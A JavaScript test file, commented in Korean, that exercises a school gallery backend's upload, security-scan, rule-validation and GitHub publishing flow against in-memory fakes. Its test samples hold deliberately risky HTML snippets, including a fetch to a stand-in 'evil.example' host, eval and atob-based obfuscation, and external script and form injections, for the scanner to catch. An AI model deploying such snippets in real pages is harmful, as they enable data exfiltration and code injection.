#!/usr/bin/env node
/* gallery-server-test.js — weather/notices-backend/Code.gs 의 「선생님 프로그램 갤러리」 절을 Node 에서 시험해요.
 * 구글 서비스(시트·캐시·속성·잠금·UrlFetch)와 GitHub 저장소를 메모리 가짜로 바꿔 끼우고 doPost 를 진짜로 불러요.
 * 실행: node tools/gallery-server-test.js            (모두 통과하면 종료 코드 0)
 *       node tools/gallery-server-test.js --write-scaffold <jm-gallery 폴더>   (기본 rules.json 을 Code.gs 에서 뽑아 써요)
 */
'use strict';
const fs = require('fs'), path = require('path'), crypto = require('crypto'), vm = require('vm');
const ROOT = path.resolve(__dirname, '..');
const SRC = fs.readFileSync(path.join(ROOT, 'weather/notices-backend/Code.gs'), 'utf8');

/* ───── 가짜 구글 서비스 ───── */
function makeEnv() {
  const props = {}, cache = {}, sheets = {}, mail = { sent: [], fail: false, email: 'teacher@school.test', quota: 100 }, gh = { files: {}, calls: [], seq: 0, token: 'ghp_TESTTOKEN0123456789abcdefghij', fail: null };
  class Sheet {
    constructor(name) { this.name = name; this.d = []; }
    getLastRow() { return this.d.length; }
    getMaxRows() { return Math.max(1000, this.d.length); }
    getRange(r, c, nr, nc) {
      const sh = this; nr = nr || 1; nc = nc || 1;
      return {
        getValues() { const o = []; for (let i = 0; i < nr; i++) { const row = []; for (let j = 0; j < nc; j++) { const v = (sh.d[r - 1 + i] || [])[c - 1 + j]; row.push(v === undefined ? '' : v); } o.push(row); } return o; },
        getValue() { const v = (sh.d[r - 1] || [])[c - 1]; return v === undefined ? '' : v; },
        setValues(vals) { vals.forEach((row, i) => { sh.d[r - 1 + i] = sh.d[r - 1 + i] || []; row.forEach((v, j) => { sh.d[r - 1 + i][c - 1 + j] = v; }); }); return this; },
        setValue(v) { sh.d[r - 1] = sh.d[r - 1] || []; sh.d[r - 1][c - 1] = v; return this; },
        setNumberFormat() { return this; }, setFontWeight() { return this; }
      };
    }
    getLastColumn() { return this.d.reduce((m, r) => Math.max(m, (r || []).length), 0); }
    getSheetId() { return 1; }
    appendRow(row) { this.d.push(row.slice()); }
    deleteRow(r) { this.d.splice(r - 1, 1); }
    deleteRows(r, n) { this.d.splice(r - 1, n); }
    setFrozenRows() {}
  }
  const ss = { getSheetByName: n => sheets[n] || null, insertSheet: n => (sheets[n] = new Sheet(n)), getUrl: () => 'https://sheet.test/' };
  const sha1 = s => crypto.createHash('sha1').update(s).digest('hex');
  const ghFetch = (url, opt) => {
    const m = /^https:\/\/api\.github\.com\/repos\/([^/]+\/[^/]+)(?:\/contents\/(.*))?$/.exec(url);
    const auth = (opt.headers || {}).Authorization || '';
    gh.calls.push({ method: opt.method || 'GET', path: m && m[2] ? decodeURIComponent(m[2]) : '(repo)', auth });
    const res = (code, obj) => ({ getResponseCode: () => code, getContentText: () => JSON.stringify(obj || {}), getHeaders: () => ({}) });
    if (gh.fail) return res(gh.fail, { message: 'x' });
    if (auth !== 'Bearer ' + gh.token) return res(401, { message: 'Bad credentials' });
    if (!m || m[1] !== 'viceom81/jm-gallery') return res(404);
    if (!m[2]) return res(200, { permissions: { push: true } });
    const p = decodeURIComponent(m[2]), method = opt.method || 'GET', f = gh.files[p];
    if (method === 'GET') return f ? res(200, { sha: f.sha, content: f.b64.replace(/(.{60})/g, '$1\n') }) : res(404);
    const body = JSON.parse(opt.payload || '{}');
    if (method === 'PUT') {
      if (f && body.sha !== f.sha) return res(409);
      if (!f && body.sha) return res(422);
      gh.files[p] = { b64: body.content, sha: sha1(body.content + (++gh.seq)) };
      return res(f ? 200 : 201, { content: { sha: gh.files[p].sha }, commit: { sha: sha1('c' + gh.seq + p) } });
    }
    if (method === 'DELETE') { if (!f || body.sha !== f.sha) return res(409); delete gh.files[p]; return res(200, { commit: { sha: sha1('d' + (++gh.seq)) } }); }
    return res(405);
  };
  const toBytes = a => Buffer.from(a.map(x => x & 255));
  const U = {
    DigestAlgorithm: { SHA_256: 'sha256' }, Charset: { UTF_8: 'utf8' },
    // Apps Script 실제 서명: computeDigest(algorithm, byte[]) | computeDigest(algorithm, string[, charset]) — 바이트 배열에 charset 을 같이 주면 오류
    computeDigest: function (alg, input, cs) {
      const sig = 'computeDigest(' + [typeof alg, Array.isArray(input) ? 'number[]' : typeof input, cs === undefined ? null : 'Charset'].filter(Boolean).join(',') + ')';
      const bad = () => { throw new Error('매개변수 (' + [alg === 'sha256' ? 'DigestAlgorithm' : typeof alg, Array.isArray(input) ? 'number[]' : typeof input].concat(cs === undefined ? [] : ['Utilities.Charset']).join(',') + ')가 Utilities.computeDigest에 대한 메소드 서명과 일치하지 않습니다.'); };
      if (alg !== 'sha256') bad();
      if (Array.isArray(input)) { if (cs !== undefined || input.some(x => typeof x !== 'number')) bad(); }
      else if (typeof input !== 'string') bad();
      else if (cs !== undefined && cs !== 'utf8') bad();
      return Array.from(crypto.createHash('sha256').update(Array.isArray(input) ? toBytes(input) : Buffer.from(input, 'utf8')).digest()).map(b => (b > 127 ? b - 256 : b));
    },    base64Decode: s => { if (typeof s !== 'string') throw new Error('base64Decode 서명 불일치'); return Array.from(Buffer.from(s, 'base64')).map(b => (b > 127 ? b - 256 : b)); },
    base64Encode: (x, cs) => { if (!Array.isArray(x) && typeof x !== 'string') throw new Error('base64Encode 서명 불일치'); if (cs !== undefined && (Array.isArray(x) || cs !== 'utf8')) throw new Error('매개변수 (number[],Utilities.Charset)가 Utilities.base64Encode에 대한 메소드 서명과 일치하지 않습니다.'); return (Array.isArray(x) ? toBytes(x) : Buffer.from(x, 'utf8')).toString('base64'); },
    newBlob: bytes => { if (!Array.isArray(bytes)) throw new Error('newBlob 서명 불일치'); return { getDataAsString: () => toBytes(bytes).toString('utf8') }; },
    getUuid: () => crypto.randomUUID(), sleep: () => {},
    formatDate: (d, tz, fmt) => {
      const k = new Date(d.getTime() + 9 * 3600000), p = (n, w) => String(n).padStart(w || 2, '0');
      const map = { yyyy: k.getUTCFullYear(), yy: p(k.getUTCFullYear() % 100), MM: p(k.getUTCMonth() + 1), dd: p(k.getUTCDate()), HH: p(k.getUTCHours()), mm: p(k.getUTCMinutes()), ss: p(k.getUTCSeconds()), XXX: '+09:00' };
      return fmt.replace(/'[^']*'|yyyy|yy|MM|dd|HH|mm|ss|XXX/g, t => (t[0] === "'" ? t.slice(1, -1) : map[t]));
    }
  };
  const ctx = {
    console, JSON, Math, Date, Object, Array, String, Number, RegExp, Error, parseInt, isFinite, encodeURIComponent, decodeURIComponent, Buffer,
    Logger: { log() {} },
    Utilities: U,
    SpreadsheetApp: { getActiveSpreadsheet: () => ss, getUi: () => ({}), flush() {} },
    CacheService: { getScriptCache: () => ({ get: k => (k in cache ? cache[k] : null), put: (k, v) => { cache[k] = v; }, remove: k => { delete cache[k]; }, getAll: ks => { const o = {}; ks.forEach(k => { if (k in cache && cache[k] != null) o[k] = cache[k]; }); return o; } }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: k => (k in props ? props[k] : null), setProperty: (k, v) => { props[k] = String(v); }, deleteProperty: k => { delete props[k]; }, setProperties: o => Object.assign(props, o) }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, tryLock() { return true; }, releaseLock() {} }) },
    MailApp: { sendEmail(o) { if (mail.fail) throw new Error('Exception: 권한이 없어요(시험)'); mail.sent.push(typeof o === 'object' ? o : { to: arguments[0], subject: arguments[1], body: arguments[2] }); }, getRemainingDailyQuota: () => mail.quota },
    Session: { getEffectiveUser: () => ({ getEmail: () => mail.email }) },
    UrlFetchApp: { fetch: ghFetch },
    ContentService: { MimeType: { JSON: 'j', JAVASCRIPT: 'js' }, createTextOutput: t => ({ t, setMimeType() { return this; }, getContent() { return t; } }) }
  };
  vm.createContext(ctx);
  vm.runInContext(SRC, ctx, { filename: 'Code.gs' });
  const post = body => JSON.parse(ctx.doPost({ postData: { contents: JSON.stringify(body) } }).getContent());
  return { ctx, props, cache, sheets, gh, mail, post };
}

/* ───── 시험 틀 ───── */
let pass = 0, fail = 0;
function ok(cond, msg) { if (cond) pass++; else { fail++; console.log('  X 실패: ' + msg); } }
function eq(a, b, msg) { const A = JSON.stringify(a), B = JSON.stringify(b); ok(A === B, msg + '  (기대 ' + B + ' / 실제 ' + A + ')'); }
function section(t) { console.log('\n■ ' + t); }
const b64 = s => Buffer.from(s, 'utf8').toString('base64');
const sha256 = s => crypto.createHash('sha256').update(s).digest('hex');
const GOOD = '<!DOCTYPE html><html lang="ko"><head><meta charset="utf-8"><title>시험 프로그램</title><style>body{font:40px sans-serif}</style></head><body><button id="b">누르기</button><script>var n=0;document.getElementById("b").onclick=function(){n++;this.textContent=n;};</script></body></html>';
const JPEG_BUF = Buffer.concat([Buffer.from([0xFF, 0xD8, 0xFF, 0xE0]), Buffer.alloc(300, 1)]);
const JPEG = 'data:image/jpeg;base64,' + JPEG_BUF.toString('base64');
const PNG = 'data:image/png;base64,' + Buffer.concat([Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]), Buffer.alloc(100, 2)]).toString('base64');

/* ═════ 1. 기본 규칙 ═════ */
section('기본 주의사항 규칙(순수 함수)');
const E0 = makeEnv(), C0 = E0.ctx;
const def = vm.runInContext('galDefaultRules_()', C0);
eq(vm.runInContext('galRulesValidate_(galDefaultRules_(), null)', C0), null, '기본 규칙은 형식 검사를 통과');
ok(Object.keys(def.checks).every(id => def.items.some(it => (it.checks || []).indexOf(id) >= 0)), '모든 점검이 어떤 주의사항에 연결돼 있어요');
ok(def.items.filter(it => it.level === 'must' && !it.human && (it.checks || []).length === 0).every(it => it.id === 'R-review' || it.ask), '점검 없는 꼭 확인 항목은 읽기 확인(R-review)과 「묻는」 항목(ask)뿐');
ok(/선생님께 직접 말씀해 주세요/.test(JSON.stringify(def.items.find(i => i.id === 'R-edit'))) && !/엄지현/.test(vm.runInContext('GAL_DEFAULT_RAW', C0)) && !/질문과 답/.test(vm.runInContext('GAL_DEFAULT_RAW', C0)), 'R-edit 문구: 선생님께 직접(게시판 질문과 답 문구는 없어요)');
const raws = [process.env.JM_GALLERY_DIR && path.join(process.env.JM_GALLERY_DIR, 'rules.json'), process.env.JM_WINDOW_RULES].filter(f => f && fs.existsSync(f));
raws.forEach(f => ok(fs.readFileSync(f, 'utf8') === vm.runInContext('GAL_DEFAULT_RAW', C0), '기본본이 글자 하나까지 같아요: ' + f));

const run = (text, meta) => vm.runInContext('galRunChecks_(' + JSON.stringify(text) + ',' + Buffer.byteLength(text) + ', galDefaultRules_(),' + JSON.stringify(meta || {}) + ')', C0);
const ids = r => ({ b: r.block.map(h => h.id).sort(), w: r.warn.map(h => h.id).sort() });
const bigData = 'data:image/png;base64,' + 'QUJD'.repeat(10000);
const SAMPLES = [
  ['good', GOOD, {}],
  ['ext script', GOOD.replace('<script>', '<script src="https://cdn.x.com/a.js"></script><script>'), {}],
  ['ext script //', GOOD.replace('<script>', '<script src="//cdn.x.com/a.js"></script><script>'), {}],
  ['fetch ext', GOOD.replace('var n=0;', 'fetch("https://evil.example/x?d="+1);'), {}],
  ['fetch local', GOOD.replace('var n=0;', 'fetch("a.json");'), {}],
  ['websocket', GOOD.replace('var n=0;', 'var w=new WebSocket("wss://x");'), {}],
  ['beacon', GOOD.replace('var n=0;', 'navigator.sendBeacon("/x");'), {}],
  ['eval', GOOD.replace('var n=0;', 'eval("1+1");'), {}],
  ['new Function', GOOD.replace('var n=0;', 'var f=new Function("return 1");'), {}],
  ['setTimeout str', GOOD.replace('var n=0;', 'setTimeout("alert(1)",10);'), {}],
  ['setTimeout fn', GOOD.replace('var n=0;', 'setTimeout(function(){},10);'), {}],
  ['iframe', GOOD.replace('<button', '<iframe src="x"></iframe><button'), {}],
  ['form ext', GOOD.replace('<button', '<form action="https://x.y/z"><button'), {}],
  ['form post', GOOD.replace('<button', '<form method="POST"><button'), {}],
  ['meta refresh', GOOD.replace('<button', '<meta http-equiv="refresh" content="0;url=x"><button'), {}],
  ['location', GOOD.replace('var n=0;', 'location.href="x";'), {}],
  ['location hash', GOOD.replace('var n=0;', 'if(location.hash=="")n=0;var m=(a==b);'), {}],
  ['parent', GOOD.replace('var n=0;', 'var t=parent.document;'), {}],
  ['localStorage', GOOD.replace('var n=0;', 'localStorage.setItem("a",1);'), {}],
  ['name 학생', GOOD.replace('<button', '<p>김하늘 학생</p><button'), {}],
  ['phone', GOOD.replace('<button', '<p>010-1234-5678</p><button'), {}],
  ['email', GOOD.replace('<button', '<p>a.b@c.kr</p><button'), {}],
  ['rrn', GOOD.replace('<button', '<p>990101-1234567</p><button'), {}],
  ['ext img', GOOD.replace('<button', '<img src="https://x.y/a.png"><button'), {}],
  ['css url', GOOD.replace('<style>', '<style>@import url(https://f.x/a.css);body{background:url("//x.y/b.png")}'), {}],
  ['big media nosrc', GOOD.replace('<button', '<img src="' + bigData + '"><button'), {}],
  ['big media src', GOOD.replace('<button', '<img src="' + bigData + '"><button'), { sources: '직접 그림' }],
  ['digits in data', GOOD.replace('<button', '<img src="data:image/png;base64,' + '9901011234567'.repeat(50) + '"><button'), { sources: 'x' }],
  ['not html', 'hello world', {}],
  ['zip', 'PK\u0003\u0004zip<html>', {}],
  ['huge', GOOD.replace('<button', '<!--' + 'x'.repeat(600000) + '--><button'), {}],
  ['long line', GOOD.replace('var n=0;', 'var s="' + 'a'.repeat(21000) + '";'), {}],
  ['atob eval', GOOD.replace('var n=0;', 'var a=atob("x");eval(a);'), {}],
  ['hex obf', GOOD.replace('var n=0;', 'var s="' + '\\x41'.repeat(14) + '";'), {}]
];
section('자동 점검 — 갤러리 창(gallery-core.js)의 점검과 같은 결과인지');
const coreFile = process.env.JM_GALLERY_CORE && fs.existsSync(process.env.JM_GALLERY_CORE) ? process.env.JM_GALLERY_CORE : '';
let core = null; if (coreFile) core = require(coreFile);
SAMPLES.forEach(([name, text, meta]) => {
  const r = run(text, meta);
  if (core) { // 2026-12 통합: 갤러리 창 점검에도 i(대소문자 무시)를 넣어 서버와 같아졌어요(예전엔 'form post' 만 예외였어요)
    const o = core.runChecks(text, Buffer.byteLength(text), meta, def);
    const cb = o.results.filter(x => x.severity === 'block').map(x => x.id).sort(), cw = o.results.filter(x => x.severity === 'warn').map(x => x.id).sort();
    eq(ids(r), { b: cb, w: cw }, '[' + name + '] 서버 점검 = 갤러리 창 점검');
  }
});
if (!core) console.log('  (JM_GALLERY_CORE 가 없어서 갤러리 창과의 비교는 건너뛰었어요)');
section('자동 점검 — 기대하는 결과');
const X = (name) => ids(run(...SAMPLES.find(s => s[0] === name).slice(1)));
eq(X('good'), { b: [], w: [] }, '얌전한 파일은 모두 통과');
eq(X('ext script').b, ['C-ext-script'], '바깥 스크립트 차단'); eq(X('ext script //').b, ['C-ext-script'], '// 바깥 스크립트 차단');
eq(X('fetch ext').b, ['C-net'], '바깥 주소 fetch 는 차단(등급 올림)');
eq(X('fetch local'), { b: [], w: ['C-net'] }, '안쪽 fetch 는 주의만');
eq(X('websocket').b.concat(X('websocket').w).includes('C-net'), true, 'WebSocket 은 걸려요');
eq(X('eval').b, ['C-eval'], 'eval 차단'); eq(X('new Function').b, ['C-eval'], 'new Function 차단'); eq(X('setTimeout str').b, ['C-eval'], '글자 setTimeout 차단'); eq(X('setTimeout fn').b, [], '함수 setTimeout 통과');
eq(X('iframe').b, ['C-frame'], 'iframe 차단'); eq(X('form ext').b, ['C-form'], '바깥 form 차단'); eq(X('form post').b, ['C-form'], 'POST form 차단');
eq(X('meta refresh').w, ['C-nav'], 'meta refresh 주의'); eq(X('location').w, ['C-nav'], '화면 이동 주의'); eq(X('location hash').w, [], 'location.hash 읽기는 통과');
eq(X('parent').w, ['C-parent'], '부모 창 접근 주의'); eq(X('localStorage').w, ['C-store'], 'localStorage 주의');
eq(X('name 학생').w, ['C-pii'], '이름 학생 주의'); eq(X('phone').w, ['C-pii'], '전화 주의'); eq(X('email').w, ['C-pii'], '이메일 주의'); eq(X('rrn').w, ['C-pii'], '주민번호 모양 주의');
eq(X('ext img').w, ['C-ext-res'], '바깥 그림 주의'); eq(X('css url').w, ['C-ext-res'], 'CSS 바깥 주소 주의');
eq(X('big media nosrc').w, ['C-copy'], '큰 그림 + 출처 없음 주의'); eq(X('big media src').w, [], '출처를 적으면 통과'); eq(X('digits in data').w, [], '그림 데이터 속 숫자는 개인정보로 오인 안 해요');
eq(X('not html').b, ['C-type'], 'HTML 아니면 C-type'); eq(X('zip').b, ['C-type'], '압축 모양 C-type'); ok(X('huge').b.includes('C-size'), '한도 넘으면 C-size');
eq(X('long line').w, ['C-obf'], '아주 긴 한 줄 주의'); eq(X('hex obf').w, ['C-obf'], '16진 코드 주의');
const hit = run(GOOD.replace('var n=0;', '\n\neval("1");')).block[0];
ok(hit.id === 'C-eval' && hit.line > 1 && hit.snip, '걸린 곳의 줄 번호·조각(' + hit.line + '줄)');

section('규칙 고치기 검사');
const V = (fn) => { const r = JSON.parse(JSON.stringify(def)); fn(r); return vm.runInContext('galRulesValidate_(' + JSON.stringify(r) + ', galDefaultRules_())', C0); };
ok(V(r => { r.checks['C-x1'] = { label: 'a', severity: 'warn', pattern: '(' }; r.items[0].checks.push('C-x1'); }), '깨진 정규식은 거절');
ok(V(r => { r.items = r.items.filter(i => i.id !== 'R-priv'); delete r.checks['C-pii']; delete r.checks['C-store']; }), '꼭 확인 항목 삭제는 거절');
ok(V(r => { r.items.find(i => i.id === 'R-send').level = 'info'; }), '꼭 확인을 info 로 낮추면 거절');
ok(V(r => { r.checks['C-eval'].severity = 'warn'; }), '막기 점검을 주의로 낮추면 거절');
ok(V(r => { delete r.checks['C-frame']; r.items.find(i => i.id === 'R-send').checks = r.items.find(i => i.id === 'R-send').checks.filter(c => c !== 'C-frame'); }), '막기 점검 삭제는 거절');
ok(V(r => { r.limits.maxBytes = 99999999; }), '너무 큰 한도는 거절');
ok(V(r => { r.checks['C-x2'] = { label: 'a', severity: 'warn', pattern: 'x' }; }), '어느 항목에도 안 연결된 점검은 거절');
ok(V(r => { r.items.find(i => i.id === 'R-send').checks.push('C-none'); }), '없는 점검을 가리키면 거절');
eq(V(r => { r.items.find(i => i.id === 'R-review').text = '고친 문구예요.'; r.checks['C-x3'] = { label: '새 점검', severity: 'warn', pattern: 'alert\\(' }; r.items.find(i => i.id === 'R-send').checks.push('C-x3'); }), null, '문구·점검 추가는 통과');

/* ═════ 2. 전체 흐름(doPost) ═════ */
section('올리기 → 승인 → 비공개 → 삭제');
const E = makeEnv(), { post, props, sheets, gh } = E;
E.props.TEACHER_PIN = '123456'; E.props.ADMIN_PIN = '987654'; E.props.GAL_FILE_AUTO = 'off'; // 이 절은 승인 흐름을 봐요(바로 전시는 alab-deploy-test.js)
const TOK = 'a'.repeat(32), TOK2 = 'b'.repeat(32);
const rules = post({ action: 'galleryRules' }), V0 = rules.version;
ok(rules.ok && V0 >= 1 && /^[0-9a-f]{64}$/.test(rules.hash) && rules.hash === sha256(rules.raw), '주의사항판 읽기(판 1, 해시 = 원문 sha256)');
const must = rules.rules.items.filter(i => i.level === 'must').map(i => i.id);
const base = (o) => Object.assign({ action: 'galleryUpload', name: '시험선생님', token: TOK, tok: TOK, clientV: 1,
  meta: { title: '시험 프로그램', desc: '1부터 세어요.', how: '1. 열기를 눌러요\n2. 숫자를 눌러요', sources: '직접 만듦', subjects: ['math'], grades: ['초5~6'], level: ['기본교육과정'], tags: [], authorShown: true, thumb: null },
  html: b64(GOOD), bytes: Buffer.byteLength(GOOD), sha256: sha256(GOOD), rulesVersion: rules.version, rulesHash: rules.hash, agreed: must, checks: { block: [], warn: [], detail: [] } }, o || {});
const withMeta = (o, m) => base(Object.assign({ meta: Object.assign({}, base().meta, m) }, o || {}));

let r;
r = post(base({ rulesVersion: 9 }));
eq([r.ok, r.error], [false, 'rules'], '다른 판 번호는 rules');
r = post(base({ agreed: must.slice(1) }));
eq([r.ok, r.error], [false, 'agree'], '동의 빠뜨리면 agree');
r = post(base({ token: 'short', tok: 'short' }));
eq([r.ok, r.error], [false, 'token'], '기기 열쇠 모양이 틀리면 거절');
r = post(base({ token: undefined, pin: '000000' }));
ok(r.ok === true, 'token 없이 tok 만 와도 받아요 · 교사 PIN 없이(엉뚱한 pin 값이 와도 무시) 이름만으로 접수'); const first = r;
ok(/^[0-9a-f]{64}$/.test(E.ctx.galSha_([1, 2, 3])) && E.ctx.galSha_('abc') === sha256('abc') && E.ctx.galSha_(Array.from(Buffer.from('abc')).map(x => x)) === sha256('abc'), 'galSha_ 는 바이트 배열·글자 모두 서명에 맞게 계산');
let thrown = ''; try { E.ctx.Utilities.computeDigest(E.ctx.Utilities.DigestAlgorithm.SHA_256, [1, 2], E.ctx.Utilities.Charset.UTF_8); } catch (e) { thrown = e.message; }
ok(/서명과 일치하지 않습니다/.test(thrown), '모의 Utilities 가 바이트 배열 + Charset 을 거절(실제 Apps Script 와 같아요)');
r = post(base({ name: '' }));
eq([r.ok, r.error], [false, 'name'], '이름이 비면 거절');
r = post(base({ html: b64(GOOD.replace('var n=0;', 'eval("1");')), bytes: undefined, sha256: undefined }));
ok(!r.ok && r.error === 'block' && r.checks && r.checks.block.some(h => h.id === 'C-eval'), '차단 점검에 걸리면 block + 점검 결과');
r = post(base({ html: b64('plain text'), bytes: 10, sha256: sha256('plain text') }));
eq([r.ok, r.error], [false, 'block'], 'HTML 아니면 block(C-type)');
r = post(base({ sha256: 'f'.repeat(64) }));
eq([r.ok, r.error], [false, 'bad'], '해시가 다르면 bad');
r = post(withMeta({}, { title: 'x'.repeat(40) }));
eq([r.ok, r.error], [false, 'bad'], '제목이 한도를 넘으면 bad');
r = post(withMeta({}, { thumb: { kind: 'image', data: 'data:image/jpeg;base64,' + Buffer.from('nojpeg').toString('base64') } }));
eq([r.ok, r.error], [false, 'bad'], 'JPEG 아닌 그림은 bad');
r = post(withMeta({}, { thumb: { kind: 'preset', key: 'nope' } }));
eq([r.ok, r.error], [false, 'bad'], '모르는 preset 은 bad');
const bigHtml = GOOD.replace('<button', '<!--' + 'x'.repeat(520000) + '--><button');
r = post(base({ html: b64(bigHtml), bytes: Buffer.byteLength(bigHtml), sha256: sha256(bigHtml) }));
eq([r.ok, r.error], [false, 'size'], '512KB 넘으면 size');
ok(!sheets['갤러리접수'] || sheets['갤러리접수'].d.length === 2, '걸린 파일은 시트에 남지 않아요(통과한 1건만)');

const up1 = post(withMeta({ checks: { block: [], warn: ['C-store'], detail: [{ id: 'C-store' }] } }, { thumb: { kind: 'image', data: JPEG }, title: '시험 프로그램 2' }));
ok(up1.ok && /^g-\d{8}-002$/.test(up1.id) && up1.status === 'pending' && up1.message, '정상 접수(id ' + up1.id + ', status pending)');
const up2 = post(base({ token: TOK2, tok: TOK2, name: '박선생', meta: { title: '모양 찾기', desc: 'x', how: '', authorShown: false, subjects: ['math'], thumb: { kind: 'preset', key: 'shape' } }, html: b64(GOOD.replace('<button', '<p>김하늘 학생</p><button')), bytes: undefined, sha256: undefined }));
ok(up2.ok && up2.checks.warn.some(h => h.id === 'C-pii'), '두 번째 접수(주의 있음, id ' + up2.id + ')');
const S = sheets['갤러리접수'], C = sheets['갤러리동의'], F = sheets['갤러리파일'];
eq(S.d.length, 4, '시트 「갤러리접수」에 헤더+3줄');
ok(F.d.some(x => x[0] === up1.id && x[1] === 'thumb') && F.d.some(x => x[0] === up1.id && x[1] === 'html') && !F.d.some(x => x[0] === up2.id && x[1] === 'thumb'), '파일 조각(그림은 image 만)이 「갤러리파일」에 저장돼요');
const crow = C.d.find(x => x[3] === up1.id);
ok(crow && crow[4] === V0 && crow[5] === rules.hash && crow[6].split(',').length === must.length && crow[1] === '시험선생님' && /^\d{4}-\d{2}-\d{2}T/.test(crow[0]), '동의 기록: 누가·언제·판번호·해시·항목');
ok(!JSON.stringify(S.d).includes(TOK) && !JSON.stringify(C.d).includes(TOK), '기기 열쇠 원문은 시트에 안 남아요');

let lastErr = null;
for (let i = 0; i < 6; i++) { const rr = post(withMeta({ token: 'c'.repeat(32), tok: 'c'.repeat(32) }, { title: 't' + i })); if (!rr.ok) lastErr = rr; }
eq(lastErr && lastErr.error, 'limit', '한 기기 하루 5건(perDay)을 넘으면 limit');

r = post({ action: 'galleryList' });
eq([r.ok, r.error], [false, 'auth'], '열쇠 없이 대기 목록은 못 봐요');
r = post({ action: 'galleryApprove', atk: 'x'.repeat(48), id: up1.id });
eq([r.ok, r.error], [false, 'auth'], '가짜 열쇠로 승인 못 해요');
r = post({ action: 'galleryRules', atk: 'x'.repeat(48), rules: def });
eq([r.ok, r.error], [false, 'auth'], '열쇠 없이 주의사항을 못 고쳐요');
const login = post({ action: 'msgLogin', pin: '987654', label: '시험' });
ok(login.ok && login.atk, '관리자 로그인(기존 msgLogin)');
const atk = login.atk;
r = post({ action: 'galleryList', atk });
ok(r.ok && r.wait.length >= 3 && r.gh.token === false && r.wait[0].id === first.id, '대기 목록(오래된 순), GH 토큰 없음 표시');
ok(!JSON.stringify(r).includes('"html":') && !JSON.stringify(r).includes(TOK), '목록에는 파일 본문·열쇠가 없어요');
const w1 = r.wait.find(x => x.id === up1.id);
ok(w1.consent.v === V0 && w1.cchecks.warn[0] === 'C-store' && w1.name === '시험선생님' && w1.how.includes('열기를 눌러요') && w1.thumb === 'image:jpg', '목록에 동의 판·올린 기기 점검·이름·사용법·그림 종류');
eq(post({ action: 'galleryList', atk, rev: r.rev }).same, true, 'rev 같으면 same');
r = post({ action: 'galleryGet', atk, id: up1.id });
ok(r.ok && Buffer.from(r.html, 'base64').toString('utf8') === GOOD && r.thumb === JPEG_BUF.toString('base64') && r.thumbExt === 'jpg', '미리보기용 본문이 그대로 와요');

r = post({ action: 'galleryApprove', atk, id: up1.id });
eq([r.ok, r.error], [false, 'ghtoken'], 'GH 토큰이 없으면 승인 안 되고 안내');
props.GH_TOKEN = 'ghp_WRONG0000000000000000000000';
r = post({ action: 'galleryApprove', atk, id: up1.id });
eq([r.ok, r.error], [false, 'ghauth'], '토큰이 틀리면 ghauth'); ok(!JSON.stringify(r).includes('WRONG'), '오류 글에 토큰이 안 나와요');
ok(/TOKEN_RENEW\.md/.test(r.message || ''), '401 이면 토큰 갱신 설명서(TOKEN_RENEW.md)를 안내해요');
props.GH_TOKEN = gh.token; gh.fail = 403;
r = post({ action: 'galleryApprove', atk, id: up1.id });
eq([r.ok, r.error], [false, 'ghauth'], '403 도 ghauth'); ok(/TOKEN_RENEW\.md/.test(r.message || '') && /만료됐거나 권한이 없을 수 있어요/.test(r.message || ''), '403 이면 알아보기 쉬운 갱신 안내');
gh.fail = 500;
r = post({ action: 'galleryApprove', atk, id: up1.id });
eq([r.ok, r.error], [false, 'github'], 'GitHub 오류는 다시 하라는 안내'); gh.fail = null;
ok(Object.keys(gh.files).length === 0, '실패 때는 저장소에 아무것도 없어요');

gh.calls.length = 0;
r = post({ action: 'galleryApprove', atk, id: up1.id });
ok(r.ok && r.status === '게시', '승인 성공');
const pf = gh.files['apps/' + up1.id + '/app.html.txt'];
ok(pf && Buffer.from(pf.b64, 'base64').toString('utf8') === GOOD, '저장소에 apps/<id>/app.html.txt 가 원본 그대로');
ok(gh.files['apps/' + up1.id + '/thumb.jpg'] && gh.files['apps/' + up1.id + '/thumb.jpg'].b64 === JPEG_BUF.toString('base64'), '대표 그림 apps/<id>/thumb.jpg');
ok(!Object.keys(gh.files).some(p => /\.html$/.test(p)), '.html 로 저장된 파일은 없어요(.html.txt 만)');
const readIdx = () => JSON.parse(Buffer.from(gh.files['index.json'].b64, 'base64').toString('utf8'));
const ent = readIdx().apps.find(a => a.id === up1.id);
ok(readIdx().v === 1 && ent && ent.status === 'published' && ent.file === 'apps/' + up1.id + '/app.html.txt' && ent.thumb === 'apps/' + up1.id + '/thumb.jpg' && ent.author === '시험선생님' && ent.authorShown === true, 'index.json 항목(작성자 표시, file·thumb 경로)');
ok(/^apps\/[A-Za-z0-9_-]{3,64}\/[A-Za-z0-9._-]{1,64}$/.test(ent.file) && /^apps\/[A-Za-z0-9_-]{3,64}\/[A-Za-z0-9._-]{1,64}\.(?:jpe?g|png|webp)$/.test(ent.thumb), '경로가 갤러리 창의 APP_RE 모양과 같아요');
ok(ent.sha256 === sha256(GOOD) && ent.bytes === Buffer.byteLength(GOOD) && ent.rules.version === V0 && ent.rules.hash === rules.hash && ent.how.includes('숫자를 눌러요'), '항목의 sha256·bytes·rules 판·how');
ok(ent.subjects[0] === 'math' && ent.grades[0] === '초5~6' && ent.title === '시험 프로그램 2' && ent.created.length === 10, '교과·학년·제목·날짜');
eq(gh.calls.filter(c => c.method === 'PUT').map(c => c.path), ['apps/' + up1.id + '/app.html.txt', 'apps/' + up1.id + '/thumb.jpg', 'index.json'], '커밋 순서: 파일 → 그림 → index.json 마지막');
ok(gh.calls.every(c => c.auth === 'Bearer ' + gh.token) && !JSON.stringify(sheets).includes(gh.token), '모든 GitHub 호출에 토큰 사용, 시트에는 토큰 없음');
ok(!(sheets['갤러리파일'].d.some(x => x[0] === up1.id)), '승인 뒤 파일 조각을 지워요');
eq(post({ action: 'galleryApprove', atk, id: up1.id }).error, 'state', '같은 것을 또 승인하면 이미 처리됨');
r = post({ action: 'galleryList', atk });
ok(r.done.some(x => x.id === up1.id && x.status === '게시' && x.commit) && !r.wait.some(x => x.id === up1.id) && r.gh.token === true && !JSON.stringify(r).includes(gh.token), '목록: 최근 처리에 게시, 토큰은 있음 여부만');

r = post({ action: 'galleryApprove', atk, id: up2.id });
const ent2 = readIdx().apps.find(a => a.id === up2.id);
ok(r.ok && ent2.author === '' && ent2.authorShown === false && ent2.thumb === 'preset:shape' && readIdx().apps.length === 2 && ent2.checks.warn.indexOf('C-pii') >= 0, '이름 숨기기는 이름이 안 들어가요 · preset 그림은 preset:키 · 주의 기록');
